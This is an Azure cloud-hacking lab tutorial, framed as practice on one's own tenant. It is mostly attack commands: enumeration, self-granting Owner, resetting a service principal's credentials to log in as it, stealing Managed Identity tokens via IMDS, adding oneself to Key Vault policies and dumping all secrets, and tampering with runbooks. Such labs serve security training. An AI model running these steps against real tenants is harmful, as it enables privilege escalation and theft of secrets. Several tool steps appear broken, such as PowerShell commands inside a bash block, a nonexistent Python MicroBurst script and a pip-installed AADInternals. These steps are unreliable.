# Azure Cloud Hacking — Lab

## Overview

Azure (Entra ID, Azure Resource Manager, Key Vault) has its own attack surface: Managed Identities that behave like service principals, storage accounts open to the world, and role assignments that escalate to Global Admin. All labs against your **own Azure tenant** (use a trial subscription — $200 credit).

---

## 1. Prerequisites

```bash
# Azure CLI
curl -sL https://aka.ms/InstallAzureCLIDeb | sudo bash
az login

# Python tools
pip install azure-identity azure-mgmt-resource azure-mgmt-storage azure-mgmt-compute
pip install azure-mgmt-keyvault azure-keyvault-secrets azure-graphrbac

# Recon tools
pip install roadrecon aadinternals azure-cli-core

# MicroBurst — Azure exploitation toolkit
git clone https://github.com/NetSPI/MicroBurst.git
cd MicroBurst
pip install -r requirements.txt
```

---

## 2. Initial Reconnaissance

```bash
# Who am I?
az account show

# List all subscriptions
az account list --output table --query '[].{Name:name,ID:id,State:state}'

# Switch subscription
az account set --subscription "SUBSCRIPTION_ID"

# List all resource groups
az group list --query '[].name'

# List ALL resources across all subscriptions
az resource list --output table

# List VMs
az vm list --query '[].{Name:name,Location:location,ID:id}' --output table

# List storage accounts
az storage account list --query '[].{Name:name,Kind:kind,HTTPS:enableHttpsTrafficOnly}' --output table

# List key vaults
az keyvault list --query '[].name' --output table

# List web apps / function apps
az webapp list --query '[].{Name:name,URL:defaultHostName}' --output table
az functionapp list --query '[].name' --output table
```

---

## 3. Entra ID (Azure AD) Enumeration

```bash
# Check your sign-in details
az ad signed-in-user show

# List all users (if permissions allow)
az ad user list --query '[].{User:userPrincipalName,Name:displayName,Enabled:accountEnabled}' --output table

# List groups
az ad group list --query '[].{Name:displayName,Membership:securityEnabled}' --output table

# List service principals (enterprise apps)
az ad sp list --query '[].{App:appDisplayName,ID:appId}' --output table

# List apps with credentials (service principals with keys/secrets)
az ad app list --query '[?passwordCredentials || keyCredentials].{Name:displayName,AppID:appId}' --output table

# Check your role assignments
USER_ID=$(az ad signed-in-user show --query id -o tsv)
az role assignment list --assignee $USER_ID --output table

# List all role assignments at subscription scope
az role assignment list --scope "/subscriptions/SUBSCRIPTION_ID" --output table \
  --query '[].{Principal:principalName,Role:roleDefinitionName,Scope:scope}' | head -50
```

### RoadRecon — comprehensive Entra ID dump

```bash
# Authenticate and gather
roadrecon auth -u user@domain.com -p 'PasswordHere'
roadrecon gather

# Launch GUI for interactive exploration
roadrecon gui
# Opens http://127.0.0.1:5000 — explore:
#   Users, Groups, Devices, Service Principals
#   Applications, Role Assignments
#   Attack paths: who can reset whose password, who can add to what group
```

### AzureHound / BloodHound for Azure

```bash
# AzureHound (BloodHound data collector for Azure)
wget https://github.com/BloodHoundAD/AzureHound/releases/latest/download/azurehound-linux-amd64.zip
unzip azurehound-linux-amd64.zip
chmod +x azurehound

./azurehound list -u user@domain.com -p 'PasswordHere'
./azurehound start -u user@domain.com -p 'PasswordHere' \
  -t NAMED_PIPE  # Output to BloodHound
```

---

## 4. Azure Role-Based Access Control (RBAC) Abuse

### Understand your roles

```bash
# What can you do?
az role assignment list --assignee $USER_ID --output table

# Which built-in roles are most dangerous?
# Owner (*) — full control
# Contributor (*) — everything except grant access
# User Access Administrator — can grant any role to anyone (escalation)
# Global Administrator (Entra ID role, not RBAC) — full Entra ID control

# Check for custom roles
az role definition list --custom-role-only true --output table
```

### Privilege escalation: User Access Administrator

```bash
# If you have Microsoft.Authorization/roleAssignments/write:
az role assignment create \
  --assignee "YOUR_USER_OBJECT_ID" \
  --role "Owner" \
  --scope "/subscriptions/SUBSCRIPTION_ID"
# You are now Owner on the entire subscription
```

### Privilege escalation: Application Administrator

```bash
# If you're Application Administrator in Entra ID:
# Add credentials to an existing service principal that has higher permissions
az ad app credential reset \
  --id "TARGET_APP_OBJECT_ID" \
  --password "NewP@ssw0rd!"

# Now login as that service principal
az login --service-principal \
  -u "APP_ID" \
  -p "NewP@ssw0rd!" \
  --tenant "TENANT_ID"
```

---

## 5. Managed Identity Attack

Every Azure resource (VM, App Service, Function, Automation Account) can have a System-Assigned or User-Assigned Managed Identity. It's essentially a service principal with roles — and it auto-rotates credentials.

### From a compromised VM with Managed Identity

```bash
# Query the Azure Instance Metadata Service (IMDS)
# Get access token for Azure Resource Manager
curl "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com" \
  -H "Metadata: true" -s | jq .

# Get token for Key Vault
curl "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net" \
  -H "Metadata: true" -s | jq .

# Get token for Microsoft Graph
curl "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://graph.microsoft.com" \
  -H "Metadata: true" -s | jq .

# Use the token
TOKEN=$(curl -s "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" \
  -H "Metadata: true" | jq -r .access_token)

curl -H "Authorization: Bearer $TOKEN" \
  "https://management.azure.com/subscriptions?api-version=2020-01-01" | jq .

# List VMs with this token (if identity has permissions)
curl -H "Authorization: Bearer $TOKEN" \
  "https://management.azure.com/subscriptions/SUBSCRIPTION_ID/providers/Microsoft.Compute/virtualMachines?api-version=2021-07-01" | jq .
```

### From compromised App Service / Function App

```bash
# App Services inject environment variables:
# IDENTITY_ENDPOINT, IDENTITY_HEADER
# Same token retrieval, different endpoint
curl "$IDENTITY_ENDPOINT?resource=https://management.azure.com&api-version=2019-08-01" \
  -H "X-IDENTITY-HEADER: $IDENTITY_HEADER" -s | jq .
```

---

## 6. Azure Key Vault Abuse

```bash
# List all key vaults
az keyvault list --query '[].{Name:name,Location:location}' --output table

# List secrets in a vault (if you have access)
az keyvault secret list --vault-name "vault-name" --query '[].id'

# Read a specific secret
az keyvault secret show --vault-name "vault-name" --name "SecretName" --query value -o tsv

# List keys
az keyvault key list --vault-name "vault-name" --query '[].kid'

# Check access policies
az keyvault show --name "vault-name" --query properties.accessPolicies | jq .

# If you have Contributor/Owner but not secret access:
# Add yourself to access policies
az keyvault set-policy \
  --name "vault-name" \
  --object-id "YOUR_OBJECT_ID" \
  --secret-permissions get list set delete \
  --key-permissions get list decrypt encrypt

# Now read all secrets
az keyvault secret list --vault-name "vault-name" --query '[].id' -o tsv | while read id; do
    name=$(basename "$id")
    value=$(az keyvault secret show --vault-name "vault-name" --name "$name" --query value -o tsv)
    echo "$name: $value"
done
```

---

## 7. Storage Account Abuse

```bash
# List all storage accounts
az storage account list --query '[].name' -o tsv

# For each, enumerate containers
STORAGE="storagename"
az storage container list --account-name $STORAGE \
  --auth-mode login --query '[].name' 2>/dev/null

# Check for anonymous access
az storage container list --account-name $STORAGE --auth-mode login \
  --query "[?properties.publicAccess != null].{Name:name,Access:properties.publicAccess}"

# If a container has blob/container public access:
az storage blob list --account-name $STORAGE --container-name "public-container" \
  --auth-mode login --query '[].name' 2>/dev/null

# Download anonymously
curl "https://$STORAGE.blob.core.windows.net/public-container/backup.sql"

# Check for anonymous write
echo "test" > test.txt
az storage blob upload --account-name $STORAGE --container-name "container" \
  --name test.txt --file test.txt --auth-mode login

# If the storage account hosts a static website:
curl "https://$STORAGE.z13.web.core.windows.net/"  # Check if accessible
```

### Automated storage scanner

```bash
# MicroBurst storage enumeration
cd MicroBurst
Import-Module .\MicroBurst.psm1
Invoke-EnumerateAzureBlobs -Base "storagename"

# Or use the Python tool:
python3 MicroBurst/Invoke-EnumerateAzureBlobs.py -b "storagename"
```

---

## 8. Automation Account Abuse

Automation Accounts often have Managed Identities or Run As accounts with high privileges.

```bash
# List automation accounts
az automation account list --query '[].{Name:name,RG:resourceGroup}' --output table

# List runbooks (PowerShell/Python scripts)
az automation runbook list --automation-account-name "AA_NAME" \
  --resource-group "RG" --query '[].{Name:name,Type:type}' --output table

# Get runbook content (check for hardcoded credentials)
az automation runbook show --automation-account-name "AA_NAME" \
  --resource-group "RG" --name "RunbookName" --query description

# If runbooks have Managed Identity with high roles:
# You can execute arbitrary code if you can update a runbook
az automation runbook update --automation-account-name "AA_NAME" \
  --resource-group "RG" --name "ExistingRunbook" \
  --log-activity-trace 0

# Publish and run the modified runbook
az automation runbook publish --automation-account-name "AA_NAME" \
  --resource-group "RG" --name "ExistingRunbook"
```

---

## 9. Logic App & Function App Abuse

```bash
# List Logic Apps (often have HTTP triggers)
az logic workflow list --query '[].{Name:name,RG:resourceGroup}' --output table

# Check Logic App trigger URLs
az logic workflow list --query '[].{Name:name,Trigger:definition.triggers}' -o json | jq .

# Function Apps
az functionapp list --query '[].{Name:name,URL:defaultHostName}' --output table

# Get function app settings (connection strings, API keys)
az functionapp config appsettings list --name "func-name" \
  --resource-group "RG" --query '[].{Key:name}' --output table

# Sometimes settings contain:
# - Storage account connection strings
# - Service Bus connection strings
# - Cosmos DB keys
# - Other service principal credentials
```

---

## 10. Full Lab Script

```bash
#!/bin/bash
# Azure security lab — run against your own tenant

echo "========================================="
echo "Azure Security Lab"
echo "========================================="

# 1. Check auth
echo -e "\n[1] Checking authentication..."
az account show 2>/dev/null >/dev/null || { echo "  Not logged in. Run: az login"; exit 1; }

# 2. Account info
echo -e "\n[2] Subscription info:"
az account list --query '[].{Name:name,ID:id,State:state}' --output table 2>/dev/null

# 3. Signed-in user
echo -e "\n[3] Signed-in user:"
az ad signed-in-user show --query '{User:userPrincipalName,ObjectID:id}' --output table 2>/dev/null

# 4. Your role assignments
echo -e "\n[4] Your RBAC role assignments:"
USER_ID=$(az ad signed-in-user show --query id -o tsv 2>/dev/null)
az role assignment list --assignee "$USER_ID" --query '[].{Role:roleDefinitionName,Scope:scope}' \
  --output table 2>/dev/null | head -20

# 5. Resource counts
echo -e "\n[5] Resources by type:"
echo "  VMs:              $(az vm list --query 'length([])' -o tsv 2>/dev/null)"
echo "  Storage Accounts: $(az storage account list --query 'length([])' -o tsv 2>/dev/null)"
echo "  Key Vaults:       $(az keyvault list --query 'length([])' -o tsv 2>/dev/null)"
echo "  Web Apps:         $(az webapp list --query 'length([])' -o tsv 2>/dev/null)"
echo "  Function Apps:    $(az functionapp list --query 'length([])' -o tsv 2>/dev/null)"

# 6. Entra ID user count
echo -e "\n[6] Entra ID users:"
az ad user list --query 'length([])' -o tsv 2>/dev/null

# 7. Service principals with credentials
echo -e "\n[7] Apps with secrets/keys:"
az ad app list --query "[?passwordCredentials || keyCredentials].displayName" -o tsv 2>/dev/null | head -10

# 8. Anonymous storage detection
echo -e "\n[8] Checking storage for anonymous access..."
for st in $(az storage account list --query '[].name' -o tsv 2>/dev/null); do
    pub=$(az storage container list --account-name "$st" --auth-mode login \
      --query "[?properties.publicAccess].name" -o tsv 2>/dev/null)
    [ -n "$pub" ] && echo "  ANONYMOUS: $st (containers: $pub)"
done

# 9. Dangerous RBAC roles
echo -e "\n[9] Owner/Contributor/UserAccessAdmin assignments:"
az role assignment list --query "[?roleDefinitionName=='Owner' || roleDefinitionName=='Contributor' || roleDefinitionName=='User Access Administrator'].{User:principalName,Role:roleDefinitionName,Scope:scope}" --output table 2>/dev/null | head -20

echo -e "\n[+] Lab complete."
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `az cli` | Azure Resource Manager + Entra ID interaction |
| `RoadRecon` | Entra ID enumeration with GUI |
| `AzureHound` | BloodHound data collector for Azure |
| `MicroBurst` | Azure exploitation toolkit (storage, automation, etc.) |
| `Stormspotter` | Azure attack path visualization |
| `AADInternals` | Entra ID / O365 exploitation framework |
| `ScoutSuite` | Multi-cloud security audit (includes Azure) |

---

## Defense Notes

- **Privileged Identity Management (PIM)** — JIT role activation, no permanent Global Admin
- **Conditional Access Policies** — require MFA, compliant device, trusted IP for all admin roles
- **Managed Identity over service principal** — no client secrets to leak
- **Key Vault firewall + RBAC** — restrict network and access policies
- **Storage Account: disable anonymous access** — and blob public access at account level
- **Diagnostic settings** — send all activity logs, Entra ID logs, and resource logs to Log Analytics / Sentinel
- **Azure Policy** — enforce HTTPS-only storage, deny public IPs on VMs, require key expiration
- **Review role assignments regularly** — `az role assignment list --all` and look for anomalies
- After this lab: run RoadRecon against your tenant and review every attack path
